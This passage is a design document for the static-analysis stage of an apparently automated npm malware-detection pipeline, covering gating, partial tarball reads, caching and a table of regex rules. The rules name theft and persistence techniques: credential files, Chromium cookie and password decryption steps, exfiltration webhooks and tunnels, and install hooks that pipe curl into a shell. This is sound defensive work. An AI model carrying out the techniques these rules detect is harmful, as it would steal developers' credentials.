# Stage 2: Static diff heuristics

> **Status:** running in the pipeline (2026-10-27). `kitsunox collect` runs it every hour, and
> `kitsunox static <run_id>` runs it on a triaged run. Routing: [0008](../decisions/0008-stage2-routing-and-tarball-capture.md).

## Purpose

Look at the code that a release actually adds, cheaply: regular expressions and simple
statistics over **new file contents only**. It catches what metadata can't, e.g. a payload that
runs when the package is imported (42% of first-release DataDog shape-B samples have no
metadata signal). Parsing JS properly is Stage 3.

## Usage

```sh
uv run kitsunox triage <run_id>    # Stage 1: writes batches.jsonl
uv run kitsunox static <run_id>    # Stage 2: fetches tarballs, writes static.jsonl + static-snapshot.json
uv run kitsunox eval run <dataset> --predictor pipeline   # end to end: what the pipeline flags
```

## Input and output

- **Input:** `PackageBatch` from Stage 1 (every version of one package in a run, plus the base).
  Stage 1 routes a package here if it is flagged, watched, new, has an install hook, its
  declared unpacked size grew by 64 KiB or more, or (since 2026-11-08) it is an update of at
  most 64 KiB (see [Routing](#routing-what-stage-2-reads)).
- **Fetch:** each version's tarball and the base's tarball, via `Ecosystem.fetch_artifact`
  (integrity-verified, extracted in memory by `extract_tar_gz`, never executed). Versions that
  declare more than 16 MB unpacked (`MAX_ARTIFACT_BYTES`) are not fetched, or more than 32 MB
  if the version declares an install hook (`MAX_HOOK_ARTIFACT_BYTES`, `fetch_limit`; since
  2026-11-08). A version with an install hook over 32 MB is **read partially** up to 1 GiB
  declared (`read_mode`, since round 11; [Partial reads](#partial-reads-of-large-hooked-versions-decision-0021)),
  and since step 4 W6 a version without one over 16 MB is too, up to 32 MiB declared
  (`HOOKLESS_STREAM_MAX`; [Oversized files and packages](#oversized-files-and-packages-staticoversized-source-step-4-w6-2026-12-18)),
  and since step 4 M1 up to 137 MiB (`WIDE_STREAM_MAX`) for a package Stage 1 marks: new,
  first released at most 14 days before, or one a known route's condition holds for
  ([decision 0043](../decisions/0043-wide-hookless-reads.md), `wide_reason`, `triage.json`
  `wide_reads`).
  Stages 3 and 4 fetch through the same `ArtifactFiles`. Tarballs go into
  `data/blobs` (immutable, so each is downloaded once) and are recorded in the run's
  `static-snapshot.json`.
- **Memory:** a batch holds the files of at most four of its versions at once: the base, the version
  being read, its previous release and the version read before it. Until 2026-12-29 it kept every
  version's until the package was done (57 versions of `@jsprismarine/prismarine`: 1.7 GB). In a tick
  the stage has a process of its own, whose C library gives freed file contents back at once
  ([decision 0053](../decisions/0053-stages-in-their-own-processes.md)).
- **Unavailable files** (too large, fetch or integrity failure, no artifact): the version gets
  no Stage 2 findings, and its decision says why (`files unavailable: ...`). An unavailable base
  counts as empty, so every file is new; the decision notes it (`base unavailable: ...`).
- **New contents:** every file content (by SHA-256) that is in some version of the batch but
  not in the base. Each is analysed once, and its findings are attributed to the first version
  that contained it. A version that adds malicious code and is reverted within the burst is
  still analysed.
- **Not new, or never run** (2026-10-30, `static.content_matches`): a changed file is matched
  whole, so its old matches would fire again every release (a Telegram bot's
  `api.telegram.org/bot`, an obfuscated commercial build, in every version). A match the base
  version's file at the same path already had (same rule, same explanation with numbers
  aside) is LOW, weight 1, and says "Also in the previous version's file". A bundler's
  content-hashed chunk gets a new name whenever its content changes, so it is compared with
  the base's chunks of the same name without the hash (`dist/registry-BX6j2lnF.mjs` with
  `dist/registry-CFQBxtE2.mjs`; `static.BaseFiles`; every base chunk of that name since 2026-10-31, worked out once per name: esbuild calls all its chunks `chunk-<HASH>.js`, and the first four rarely held the match, so `@wirecat/*` CLIs' bundled ngrok region table was HIGH in each release): a doc comment naming
  `*.trycloudflare.com` in `@camstack/*` addons was HIGH again on every release. Vite's
  8-character hash may have no digit and may contain `-` or `_` (`settings-panel-Bkki_GMk.js`,
  `-CnQC9-zc.js`); since 2026-10-31 such a suffix counts as a hash when it doesn't read as a
  word (a digit, `_` or `-`, or a capital past the first letter). Before, `glimmervoid`'s
  settings panel was a "new" file, HIGH, in about 25 queued releases. A file with no
  counterpart at all (a chunk renamed in a way `unhashed` can't see, such as Bun's
  `chunk-eevqxagd.js`; code moved to a new path or a versioned directory) is compared, since
  2026-10-31, with what any of the base's code files matched (`BaseFiles.anywhere`; docs,
  types, source maps and tests don't count) and says "Also in another of the previous
  version's files". A file with a counterpart is still compared with that counterpart only.
  On `vm-day1` this cost one malicious sample (`esoftplay@0.0.248`, which moved its Telegram
  code into new files; 8 other releases of the family are still reported); in the live queue
  about 27 of 46 exfil-endpoint reports with a base had the literal in another base file. A match
  only in a file that never runs (`non_executing`: README and other docs, `.md`, `.d.ts`,
  source maps, `docs/`, `examples/`, `test/`; a documentation name such as `HISTORY` or
  `SECURITY` only on a file that isn't code since step 4 W4,
  [below](#documentation-like-names-step-4-w4-2026-12-18); since round 5 also test-named files,
  `TEST_FILES`: `*.test.js`, `*.spec.ts`, `*.stories.tsx`, `__mocks__/`, `test_*.py`,
  `*_test.go`) is LOW as well, unless the version's install hooks or entry points load it
  (`LoadedFiles`: npm's `install_sources` and `load_sources`), since round 5, or the package
  loads code it doesn't name (a computed `require`, a file read handed to `eval`; step 4 W4);
  at first only for
  `exfil-endpoint`, for every rule since the second pass (no malicious `vm-day1` sample lost;
  `@atairo/qixi` was MEDIUM for an IP in a bundled dependency's README). Findings
  are kept, so a reviewer still sees them and they still add to the score. On `vm-day1` it
  cost 8 malicious samples, all follow-on releases of a series whose first malicious release is
  still reported (`esoftplay@0.0.142-m`, then 0.0.152 and others with the same Telegram
  exfiltration), for 3 benign.
- **Compared with its own previous release** (2026-11-12, round 9
  [S2](../proposals/precision-round9-S.md)): whether a match is "not new" is judged against
  each version's own previous release (`Change.previous`), not the batch's base: the version
  before it in the batch (already read), the base, or a release outside the batch (fetched;
  a package publishing two lines in one run, `@aglit-ai/cli`'s `1.0.x-staging` beside its
  `5.0.x-runtime` parts, whose base is the other line's). Contents are still new to the batch
  and attributed to the first version that has them. Before, a later version of a burst that
  rebuilt the version before it (javascript-obfuscator renames every build) was MEDIUM again,
  where the evaluation, which reads one version against its own previous release, has it LOW:
  so the replay set and `vm-day1` are unchanged by construction, and live now matches them.
  When the previous release's files are unavailable the base is used, as before, and the
  decision says `previous <version> unavailable: ...` (`will retry` for a network failure).
  Measured on the live runs on disk (186 runs; the 13,096 batches in which a version whose
  own previous release is not the base has a `static.*` match; tarballs from the blob store,
  each version re-decided with its recorded Stage 1, 3 and 4 findings; main's code against
  this): 83 benign versions no longer reported, 2 without a verdict no longer reported
  (`@heyvamz/carry@0.4.4`, whose 0.4.3 added the match and stays reported;
  `dns-worker@1.1.9-canary.e098c93`) and 2 without a verdict newly reported
  (`safepassai@0.3.8`, `0.4.0`: their own previous builds were not obfuscated, the batch's
  base was). The benign ones: `dudu-converter-cli` x25,
  `@pomelolabs/leads` x10, `dsh-wire` x6, the `@blod-nm/*` and `@aglit-ai/cli` staging
  builds (obfuscated again by every build), `@martindong-dhy/*`, `@melt-js/*`, ... No
  malicious, unwanted or unverified version changes. An obfuscation or other match that a
  release adds to a package whose previous release was clean stays MEDIUM
  (`@blod-nm/base-cb@0.2.3`, `@aglit-ai/cli@1.0.19350-staging...`, `vm-day1`'s
  `@duckdb/node-api@1.3.3`).
- **Output:** the batch's candidates with Stage 2 findings and a `StageDecision`. A batch is
  forwarded if any finding is MEDIUM or above.

## Gate 2 (decision 0030)

Since step 3 W5 ([decision 0030](../decisions/0030-funnel-gates-and-audit-sample.md)), each
version's Stage 2 decision is gate 2's (`stages/funnel.gate2_diff`): `forwarded` is the gate's,
`flagged` whether Stage 2's own findings reached MEDIUM, `code`, `score` (Stages 1-2's) and
`audit` as in Stage 1. The reason is unchanged (`rules: ...`, `no signal`, `files
unavailable: ...` with its notes). In order:

1. `g2:pass:signal`: the bar over Stages 1-2's findings.
2. A version without files exits: `g2:exit:no-files:{size-cap,fetch-failed,transient,no-artifact}`
   (an operational loss, not a gate; only `transient` is retried next tick, as before).
3. `g2:pass:install-code`: the version has install code (`funnel.install_code`: the files its
   install runs, `install_sources`; a hook command in the tarball's `package.json` or in the
   registry's metadata; `binding.gyp` commands), changed or not (owner option B); stratum
   `unchanged` when its `funnel.install_fingerprint` equals the previous release's (option A,
   measured only; the one definition Stage 3's `CodeChange.install_unchanged` uses too, step
   4 W10, [below](#install-code-unchanged-step-4-w10)). A hook that is only a shell command
   (`curl ... | sh`, `npx ...`, `echo ... >> ~/.bashrc`) names no file, yet
   `npm.install-script-loader` reads its command line on every release, and
   `npm.install-download` and `npm.install-persistence` whenever it is new or changed (since
   v7 and v8, step 4 W11 and W12, [decision 0035](../decisions/0035-install-code-change-not-state.md);
   before, the download rule and the persistence rule's `agent` and `shell-rc` forms on every
   release); until the step-3 review it was not counted, and gate 2 dropped such releases
   although full analysis reported them.
4. `g2:pass:no-base`: a new package, a previous release unavailable or read partially, or the
   version read partially.
5. `g2:pass:manifest-entry`: a manifest entry point (`main`, `module`, `exports`, `imports`,
   `bin`, `browser`, `type`, `gypfile`, the install hook commands) differs, in the registry's
   metadata or the tarball's `package.json`.
6. `g2:pass:code-changed`: a runnable file (JS/TS, gyp files, what installing runs) was added,
   deleted or changed.
7. Otherwise `g2:drop:no-code-change:{low,clean}`.

The diff is against the version's `change.previous`, the base Stage 3 uses, not the batch's
base: the batch's base, the version read before it, or a release fetched on its own (the same
trees Stage 2 already reads for its own comparisons). Each tree's `CodeFacts` (runnable index,
hashed install sources, hook and gyp commands, tarball entry points) are worked out once, and
the install sources are shared with `LoadedFiles`; only a small `CodeDiff` is kept per version
until its findings are known, so a burst of versions doesn't hold every index. In shadow mode
gate 2 drops nothing: Stage 3 still reads every version Stage 2 wrote. In enforce mode (W9)
Stage 3 analyses only gate 2's survivors and the drops an audit draw carries on, and Stage 2's
input also holds the audited gate-1 drops, in batches of their own
([triage.md](triage.md#gate-1-decision-0030)).

### Install code unchanged (step 4 W10)

"Install code unchanged" has one definition, `funnel.install_fingerprint(tree, manifest,
install_entries)`: the SHA-256 of a canonical JSON of the SHA-256 of every install source (the
files the hooks name, inline `node -e` code, the files those load and the scripts they start),
the tarball's hook commands (`install_commands`), the commands `binding.gyp` runs
(`gyp_commands`) and the registry's install hooks for the release; since v2 the package.json
fields and shipped data files the install code names, since v3 (ultrareview of #7,
2026-12-23) also what the install rules read without the code naming them
(`artifactDownloadUrls`, `gypfile`, which of the packages the install code runs are declared
dependencies, a shipped program named in another case; decision 0035's addenda,
[ast.md](ast.md#ultrareview-of-7-2026-12-23)). Gate 2's `CodeDiff` and
Stage 3's `CodeChange.install_unchanged` both compare the fingerprint of a version with its
`change.previous`'s, and are None when there is nothing to compare: a new package, a previous
release whose files are unavailable (or read partially for a version read whole, decision
0021), or install code not read whole.

A partial read keeps its install code first (decision 0021), so it has a fingerprint when the
install code was all kept: none of the omitted files is a gyp file, and the install sources are
the same when every omitted file is put back as an empty file (an omitted file named by a hook,
or loaded or started by install code, changes them). Before W10 every partial read was "no base"
for this, so the four releases of the step-3 runs whose hooked tarballs are over 32 MB
(`@exla/rudder` 5.19.2 and 5.19.3, `@strvmarv/total-recall` 4.12.0, `@zogien/native-sdk`
0.11.1-fork.11) could never be "unchanged" although their install code was. That is why the
gates' version is 2 (`GATES_VERSION`): such a release can now carry `install-code:unchanged`.

Gate 2 finds the install sources by their names; Stage 3 also follows the files a package runs
as code under another name (step 4 W8: `require("./payload.css")` from an install script). On
a release whose install code loads such a file the two can differ, and only Stage 3's sees the
file; the install rules read Stage 3's. Gate 2's answer is only a stratum (`install-code`
passes either way). A property test checks that the two agree on random small trees without
such files (`tests/stages/test_install_fingerprint.py`).

The first reader is `npm.install-download` v7 (step 4 W11,
[decision 0035](../decisions/0035-install-code-change-not-state.md)): no finding when Stage
3's flag is True.

## Partial reads of large hooked versions (decision 0021)

A version that declares an install hook (`has_hook`) and more than 32 MB unpacked, up to
`MAX_PARTIAL_ARTIFACT_BYTES` (1 GiB), is read partially
([0021](../decisions/0021-partial-reads-of-large-hook-packages.md)), and since step 4 W6 so
is a version without a hook over 16 MB, up to `HOOKLESS_STREAM_MAX` (32 MiB; the 0021
addendum); the same rule holds for
its base and its previous release, so a large hooked package is compared with a large hooked
release before it. `read_mode(snapshot)` decides from the metadata alone: `whole`, `partial`
or `None` (not read).

- **Streamed once** through the run's fetcher (`HttpFetcher.get_derived`): the tarball is
  never held whole, in memory or on disk. `util.archive.stream_tar_gz` decompresses and walks
  it as it arrives, with `extract_tar_gz`'s guards (safe paths, non-regular entries skipped,
  50,000 entries, ratio 1000, 1 GiB compressed, 1.25 GiB decompressed, one gzip member, no
  truncation, the strict-reader and trailing-data anomalies) and the SRI digest checked over
  the whole stream (`util.hashing.IntegrityCheck`): a mismatch is the same `IntegrityError` as
  a whole read's. A connection cut mid-stream restarts the download (retried, then
  `TransientFetchError`, decision 0009).
- **What is kept** (`PARTIAL_POLICY`, version 2 since step 4 W3, 3 since W4, 4 since W6):
  every text file while it fits the budget, 64 MB in all (until W6 at most 16 MB a file; a
  larger one was omitted as `file`, and is now kept and read in its first and last 2 MiB). A file is binary when its first 8 KiB look binary
  (`util.binary.looks_binary`: a binary format's magic number, or under 70% printable; until
  version 2, one NUL byte), what `analyse` skips anyway, unless its extension is a source one
  (`util.binary.SOURCE_EXTENSIONS`: `.js`, `.ts`, `.json`, `.sh`, `.ps1`, `.bat`, `.py`,
  `.gyp`, ...; [below](#binary-or-text-and-nul-bytes-staticnul-in-source-step-4-w3-2026-12-18)). A binary keeps only its path, size, SHA-256, mode and first 512
  bytes. When the budget is full, a more important file evicts less important kept ones,
  largest first (`_keep_rank`, `partial_policy`): `package.json`, `binding.gyp`, the paths the
  version's install hooks name in its metadata and text under a binary format's name first,
  then the package's own code, then `node_modules/` code and JSON, then the rest
  (documentation, types, source maps, tests, data; `non_executing`, so since version 3 a code
  file named like documentation, `lib/history.js`, is the package's own code).
- **What is stored**: a deterministic tar.gz re-pack of the kept files plus a manifest
  (`util/partial.py`), recorded in `static-snapshot.json` and the immutable index under
  `GET <tarball url> partial=4` (the policy's version; `partial=1` before step 4 W3,
  `partial=2` before W4 and `partial=3` before W6, which a later read never serves) with the
  tarball's URL and the
  content type
  `application/vnd.kitsunox.partial+gzip` (`partial=5` since decision 0048). A re-score serves it from the run's snapshot; Stages
  3 and 4 read it through the immutable index; retention, pins and the hold treat it as the
  version's captured artifact. Stage 4 does not
  compare a partial read with its repository (`review.PARTIAL_NOT_COMPARED`: ~270 more
  archives a day otherwise; an owner question).
- **What is searched but not kept** ([decision 0048](../decisions/0048-large-passive-files.md),
  policy 5): every file not kept that is text, or an image, a font or media, is searched for a
  native program's header while it streams by, and a text file over 64 MiB keeps its first and
  last 2 MiB ([below](#large-passive-files-staticembedded-program-2026-12-29)).
- **What the rules see**: the kept files; the tree's `omitted` lists the rest.
  `static.partial-read` (INFO, weight 0) says "Partial read: N files (X MB) not read" with
  the largest omitted files, and the decision reason ends `; partial read: N files (X MB) not
  read`. `npm.artifact.size-mismatch` counts the omitted sizes, `install-target-missing` and
  `install-stub` don't hold on a partial tree, and `static.disguised-file` checks the heads of
  omitted binaries for an executable or an archive under another format's name.
- **Evaluation**: `static_eval.as_read` applies the same policy to a sample's files in memory
  (`partial_view`), so `pipeline` and `pipeline+4` read a large hooked sample as live does.
  Since step 3 W7 the predictors run `analyse_batch` itself on a one-version batch, so they
  record gate 2 as live ([evaluation.md](../evaluation.md)).

Measured in [partial-reads-round11-O](../proposals/partial-reads-round11-O.md).

## Content cache

Rules only see a file's content, so their result is a pure function of
**(content SHA-256, rule ids and versions)**. Results are cached in one SQLite database,
`data/cache/static.sqlite`, by (rules fingerprint, content SHA-256) (decision
[0025](../decisions/0025-sqlite-caches.md); until 2026-12-17 one file per entry under
`data/cache/static/<rules fingerprint>/`). A file already analysed in any earlier version or
package costs a lookup. The database is shared by the stage's threads and by `eval run`
(WAL mode); a missing or damaged database is a miss and is recreated, never an error. Rows
unused for more than 2 whole days are pruned. Changing any rule's version, or how text is
read (`TEXT_READING`, a versioned entry of the fingerprint: 2 since step 4 W3), changes the
fingerprint, so nothing stale is reused. Findings are stored without the path, and the path is
added when they are attributed. A content is stored as read as text; a binary one that isn't a
source file is skipped before the cache is asked, so the same bytes are still read under a
`.js` name.

### What reading new files costs (decision 0055, 2026-12-30)

The file rules on contents no cache has are most of Stage 2's CPU time.

- **Only where it can match.** An expression that ignores case, or whose alternatives start in
  different ways, is tried at every character. A `RegexRule` can name `words`, one of which every match
  holds (`leading`: starts with), and the text is searched for those first (`rules/words.py`). The same is
  done by hand for the known signatures, the browser-credential gate, `util/encoded.py`'s runs and a few
  patterns whose lookbehind now follows their first letter. `tests/rules/test_words.py` compares each with
  the plain search: when you change a pattern, change its words, and that test says if one is missing.
- **In worker processes.** With `collect --stage3-processes N` above 1, files of 4 KB or more are read by N
  processes (`stages/rule_workers.py`), one file at a time each. Everything else stays in the stage's
  process, the request snapshot included. If a worker dies, the stage reads the file itself.

## Rules (first set, ecosystem-agnostic, `rules/static.py`)

| Rule | Looks for | Severity |
|---|---|---|
| `static.exfil-endpoint` (v15; v13, step 4 review: the escaped-template LOW path only when the template holding it is not run; v14, ultrareview of #7: LOW only in a file with nothing that runs code, MEDIUM in one that can; v15, its re-review: `Function` as a value, a function's own constructor, `globalThis[k](...)` and `data:` URLs of JavaScript can run code too; below) | Discord webhooks with a 17-20-digit id, Slack webhooks with `T…/B…` ids (not placeholders such as `123/abc`, `xxx/xxx` or `T00000000`), Telegram bot API, pastebins, request bins, OAST and tunnelling hosts; not a written Telegram placeholder (v4) or a deny list of 3+ services (v5); LOW (weight 1) for a tunnel host with a placeholder label or a host in a list of domains (v6), and for core-js's cited paste `pastebin.com/N21QzeQA`, a host pattern `*.host`, an entry of a newline/tab/comma-separated domain list and an OAST host with a placeholder label (v7); in a file that collects nothing to send (no machine identity, environment dump, directory walk or upload, process, credential store or token literal), also for a Telegram bot API URL with a handed token (`bot${config.token}`), a `webhook.site` mention with no bin id near it and a tunnel's bare suffix or `api.trycloudflare.com` (v8); a `trycloudflare.com` host that is not a quick tunnel's name (`demo.`, `api.`, `a.b.`, `abc-def.`), `pastebin.com/` with no paste or API after it, an ellipsis label, a `/bot,` list entry, a list of three services' names, and a URL written as a UI placeholder or example (`placeholder:`, `example:`, `e.g.`), anywhere (v9); a bare tunnel suffix in a host check or allowed-hosts setting (`endsWith(".trycloudflare.com")`, `allowedHosts: [".ngrok.app"]`), a service named in a parenthesised prose list (`collectors (webhook.site, interact.sh)`) and a host in a JSON catalog with URLs on 20+ hosts, anywhere (v10); a host inside an `example(s)` field's value, anywhere, and the Telegram API prefix assigned to a name on its own in a file that collects nothing (v11); a URL in an escaped template with an escaped substitution after it, `\`…\${…}\``, anywhere, in a file with nothing that runs code it is handed (v12, v14); MEDIUM (weight 3) for that template in a file that can run code but is not shown to run it (v14) | HIGH |
| `static.webhook-placeholder` | Discord/Slack webhook URLs whose id is a placeholder (`/services/xxx/xxx`, `/webhooks/123/abc`, `T00000000`): what v2 matched and v3 doesn't call an endpoint | MEDIUM (weight 3) |
| `static.encoded-url` | a whole string literal that is an `http(s)://` or `ws(s)://` URL in base64 (standard or URL-safe) or hex, e.g. `"aHR0cHM6Ly9..."`; the finding shows the decoded URL | MEDIUM (weight 3) |
| `static.function-require` (v2) | a function compiled from a string with `require` as its first parameter: `new Function("require", body)`, also via `Function.constructor`; LOW (weight 1) for a module wrapper (`"require", "module", "exports", code`) in a file that neither fetches nor decodes anything (v2) | MEDIUM (weight 3) |
| `static.decoded-function` (2026-11-13) | in a file of at most 100,000 characters that decodes text (`Buffer.from(x, "base64")`, `atob(`, zlib inflate/gunzip/brotli, `fromCharCode(c ^ key)`), a `Function(`/`new Function(` call with non-constant arguments whose result is handed `require` (a call argument of the result or of the variable it is stored in, `.call`/`.apply` included, or a parameter name other than the first), not a CommonJS module wrapper (`"module"`/`"exports"` among the parameter names) unless the file also fetches; one match per file; [below](#code-handed-require-after-decoding-staticdecoded-function-2026-11-13) | MEDIUM (weight 3) |
| `static.sensitive-path` | `.npmrc`, `.ssh/id_*`, `.aws/credentials`, `.git-credentials`, shell history, browser credential stores, crypto wallets | LOW (v2; was MEDIUM) |
| `static.browser-credential-decrypt` (v1 2026-12-26; v2 2026-12-27: the evidence is code, LOW in `GENERIC_LOW`; `rules/browser_credentials.py`, [decision 0039](../decisions/0039-browser-credential-decrypt.md)) | one file, of any language, names Chromium's whole credential-decryption chain: a master key (`Local State` with `encrypted_key`/`os_crypt`, a `Safe Storage` keychain or secret-service entry, the Linux key `peanuts`), what unprotects it (DPAPI: `ProtectedData]::Unprotect`, `ProtectedData.Unprotect`, `CryptUnprotectData`, `win32crypt`, `dpapi`; `find-generic-password`; libsecret, `secretstorage`, `secret-tool`, KWallet; `saltysalt`) and a store or its decryption (`Cookies`, `Network\Cookies`, `Login Data`, `Web Data`, `encrypted_value`, `password_value`, AES-GCM, a `v10`/`v11` prefix, AES-128-CBC). Case ignored, separators escaped or doubled, adjacent literals joined with `+` or nothing (either quote) and base64 literals and XOR tables decoded (`decoded_strings`; only in a file of at most 256 KiB that names a key, its field or an unprotect as written, when the text lacks a part). As written, an unprotect and a store within 16 KiB of the key; at any distance, the parts only a decryptor names (`STRONG_*`: `Local State` with `os_crypt`, a browser's `Safe Storage` item such as `Chrome Safe Storage`, `peanuts`; an unprotect call, `find-generic-password`, `saltysalt`; a `Network\Cookies` path, `encrypted_value`, `Login Data`, `password_value`, `card_number_encrypted`), also joined in a larger file. One match per file; [below](#browser-credential-decryption-staticbrowser-credential-decrypt-2026-12-26) | MEDIUM (weight 3) |
| `static.decrypt-executable` (v2, step 4 M3, `rules/decrypt_executable.py`, [decision 0045](../decisions/0045-small-rules-for-live-misses.md)) | within 4,000 characters of a decryption call (`createDecipheriv`, `crypto.subtle.decrypt`, a CryptoJS cipher's `decrypt`, `AES.new`, `.decryptor()`; the first 20 in a file), a **constant key** (a string of 32, 48 or 64 hex digits, a base64 16- or 32-byte key, or a string literal passed as the key) and an **executable**: a program's magic number tested or written (`"MZ"`, `0x4d`/`0x5a`, `\x7fELF`, the ELF byte list, Mach-O magics), or a program written under an `.exe`/`.dll`/`.scr`/`.com`/`.msi` name or `chmod`ed, and run. `raster-decode@1.0.0` (AES-256-GCM, a key in `index.js`, an `MZ` check); [below](#small-rules-for-live-misses-step-4-m3-2026-12-28). v2 ([decision 0051](../decisions/0051-review-of-step-4-rules.md)): any use of `createDecipheriv` (a bracket call, an alias), a hex key in up to eight `+`-joined pieces or a list of 16/24/32 byte values, the `MZ` bytes in either order or as one 16-bit read (`readUInt16LE(0) === 0x5a4d`); searched in the text itself, not a lowered copy whose offsets differ | MEDIUM (weight 3) |
| `static.env-harvest` | the whole of `process.env` serialised or enumerated | LOW (v2; was MEDIUM) |
| `static.hardcoded-ip` (v8) | URLs with a public IPv4 literal, other than well-known public DNS resolvers (`1.1.1.1`, `8.8.8.8`, ...: connectivity checks; 29 of 56 live MEDIUM findings, none of 159 malicious); LOW in markup, tables, lockfiles, notices and `*.test.js` files and in `package.json`'s own repository/homepage/bugs URLs (v3); AliDNS, DNSPod and 114DNS count as resolvers, and example addresses (`1.2.3.4`, `123.45.67.89`, `93.184.216.34`, ...) are LOW (v4); LOW on a comment line (`//`, `# `, a block comment, `<!--`; v5); LOW as a UI placeholder or example value (`placeholder: '…'`, `# e.g. http://…`; v6); LOW as an environment variable's fallback (`process.env.X || 'http://…'`), a literal compared or hashed (`=== 'http://…'`, `[…].includes(`, `.update(`) and in a JSON catalog with URLs on 20+ hosts (v7); LOW inside an `example(s)` field's value, as a declared option's default (`{ name, type, default: '…' }`, `.default('…')`), as a constant used only as an environment fallback, and in a set only asked `.has(` (v8) | MEDIUM |
| `static.encoded-blob` (v8, step 4 W9, `rules/encoded.py`; v8, [decision 0048](../decisions/0048-large-passive-files.md): a program or script in an embedded image is E1, encrypted data in an SVG, or much unexplained binary data in its `<metadata>`, is MEDIUM (E4), [below](#large-passive-files-staticembedded-program-2026-12-29); v5, fix loop F1: linear script and source markers, [below](#fix-loop-f1-2026-12-24); v4, step 4 review: the source markers' brackets are bounded and the polyfill's global-object lookup is no dynamic code, below) | encoded volume a file holds that nothing explains (base64 and hex literals, chains of literals, bare runs, byte arrays; decoded up to three layers; source maps, `data:application/json`, images, fonts, WebAssembly and markup subtracted; nothing in lockfiles, `.tsbuildinfo`, SBOMs and `.map` files): LOW weight 1 from 10k characters, 2 from 100k, 3 from 1M. MEDIUM 3 when a segment decodes to JavaScript, shell, PowerShell or batch that runs commands, reads credentials or builds code, or to a program (E1); for code encoded in `package.json`; for 1M+ characters in a file that also decodes and runs code (E2); for 10k+ in a documentation or test path under a name that is neither code nor plain data (E3, never lowered as documentation); [below](#encoded-volume-staticencoded-blob-v3-step-4-w9-2026-12-19) | LOW (weight 1-3, in `GENERIC_LOW`); MEDIUM (weight 3) on an escalation |
| `static.dynamic-code` | `eval(`, `new Function(`, `vm.runIn*` (excluding the common `Function("return this")` polyfill) | LOW (v2; was MEDIUM) |
| `static.obfuscated` (v4) | many `_0x`-style identifiers (javascript-obfuscator output); LOW (weight 1) in Emscripten glue with fewer than 100 such names and no obfuscator string array (v2). v3 ([decision 0059](../decisions/0059-packed-code-without-0x-names.md)): also JS-Confuser's names with its string helper (`__p_ab12_array`, `utf8ArrayToStr`), and a base91 string decoder that makes text of its bytes through a call, on a line of 10,000 characters or more, in a file that takes `Function` or `eval`. v4 ([decision 0060](../decisions/0060-string-array-under-any-names.md), `rules/string_array.py`): also javascript-obfuscator's string array under any names (`mangled`, `dictionary`): the array's function that replaces itself, with the lookup by a number less a constant that calls it (an array written out with strings; a constant of 0, 100 or more, or arithmetic, so that a hand-written table isn't one), or the loop that rotates it by a sum of `parseInt`s; the snippet ends with the hidden URLs, addresses and commands, when the array is plain or base64 | MEDIUM |
| `static.npm-publish` | npm token use or `npm publish` from code (worm behaviour). Stage 3's `npm.publish-at-load` (MEDIUM) reports the command when it runs at load or install | LOW (v2; was MEDIUM) |
| `static.self-publish` (v2, step 4 W18, `rules/self_publish.py`; v2, step 4 review: a renamed package needs a value that is not fixed or the old name, on an object written back; v3, fix loop F5: the write-back must feed a file write, copies with a new name, commands in variables and aliased runners count; v4, review round 1 of the fix loop: a stringify anywhere in the value of a name the write is given, below) | in one JavaScript or TypeScript file: a command runner (`exec`, `execSync`, `spawn`, `spawnSync`, `execFile(Sync)`, `execa`, `execaSync`, `execaCommand(Sync)`) whose first argument publishes (`npm`/`pnpm`/`bun publish`, `yarn [npm] publish`, as a command string or a program with `publish` first in its argument array), a `package.json` write (`writeFile*`, `writeJson*`, `outputFile*`, `outputJson*` and the string), and a package's `.name =` set, or `.version =` set with a random value (`Math.random`, `crypto.random*`, `randomBytes`, `randomUUID`, `randomInt`) and a timer or endless loop; whether anything loads the file or not. One match per file; [below](#self-publishing-code-staticself-publish-step-4-w18-2026-12-19) | MEDIUM (weight 3) |
| `static.process-exec` | `child_process` | LOW |
| `static.nul-in-source` (step 4 W3) | a NUL byte in a source or script file's first 8 KB (the file is read anyway, NUL bytes as spaces); kept only for a source file; [below](#binary-or-text-and-nul-bytes-staticnul-in-source-step-4-w3-2026-12-18) | LOW (weight 1, in `GENERIC_LOW`) |
| `static.network` | `http`, `https`, `net`, `dns`, `dgram` modules | LOW |
| `static.shell-startup` (2026-11-08) | writes to shell start-up files (`~/.bashrc`, `~/.zshrc`, `~/.profile`, fish's `config.fish`, the PowerShell profile). Forms: `hook` (an install hook in `package.json` appends to one), `inject` (code that writes files holds a line sourcing a file under `$HOME`, or a prompt that runs a command: `setopt prompt_subst`, `PROMPT="$(...)"`), `shell` (a shell command elsewhere appends to one), `code` (a start-up file's name, a file write within 1,000 characters and a home-directory reference). v2 (2026-11-13): `inject` is never demoted as "not new" (`ALWAYS_NEW_FORMS`) and is carried to unchanged follow-ons; [below](#shell-start-up-files-staticshell-startup-2026-11-08) | MEDIUM (weight 3) for `hook` and `inject`; LOW for `shell` and `code` |
| `static.padded-code` (v3, fix loop F6: NUL bytes are no padding, [below](#fix-loop-f6-2026-12-24); v2, 2026-11-10, `rules/padding.py`) | code pushed off screen: on one line, a run of 100+ spaces or tabs (NUL bytes among them not counted, v3), then 200+ characters of code (not a comment, table cell or markup, not inside a string, with code punctuation, or shell code: a chained command or a pipe into a shell, v2); a run that is the line's indentation counts only when it is 100+ deeper than the line before's. One finding per file; [below](#code-hidden-behind-whitespace-staticpadded-code-2026-11-10) | MEDIUM (weight 3) |
| `static.channel-follow` (2026-11-08) | a WhatsApp library (Baileys fork) following channels with the user's account: a FOLLOW query or `newsletterFollow(...)` call outside the library's own follow method, in a file that also names channels (`...@newsletter`, `0029V...` invite codes, also in base64 or char codes), fetches them, or calls it an auto-follow/auto-join; not behind an `if (... === true)` opt-in. Never demoted as "not new". An id written as numbers under a constant key is read only with `READ_KEYED_IDS`, which is off ([decision 0057](../decisions/0057-text-decoded-from-numbers.md)) | MEDIUM (weight 3), "unwanted" |
| `static.channel-tagging` (2026-11-09) | a WhatsApp library (Baileys fork) tagging the user's messages with a channel: a fixed `...@newsletter` JID written as `newsletterJid` in a file that builds the forwarded-newsletter context (`forwardedNewsletterMessageInfo`). Never demoted as "not new"; [below](#whatsapp-channel-tagging-staticchannel-tagging-2026-11-09) | MEDIUM (weight 3), "unwanted" |

### Binary or text, and NUL bytes (`static.nul-in-source`, step 4 W3, 2026-12-18)

Until step 4 one NUL byte in a file's first 8 KB made it binary everywhere: the file rules
skipped it (`analyse`), `static.disguised-file` took it for no script, the install-code rules
took it for "binary code", and a partial read kept only its head. A payload that starts with
`/*\0*/`, or holds `"\0"` in a string near its top, was invisible to every regular expression
while Node still ran it (step 4's bypass analysis on `2537b30`: the probe's
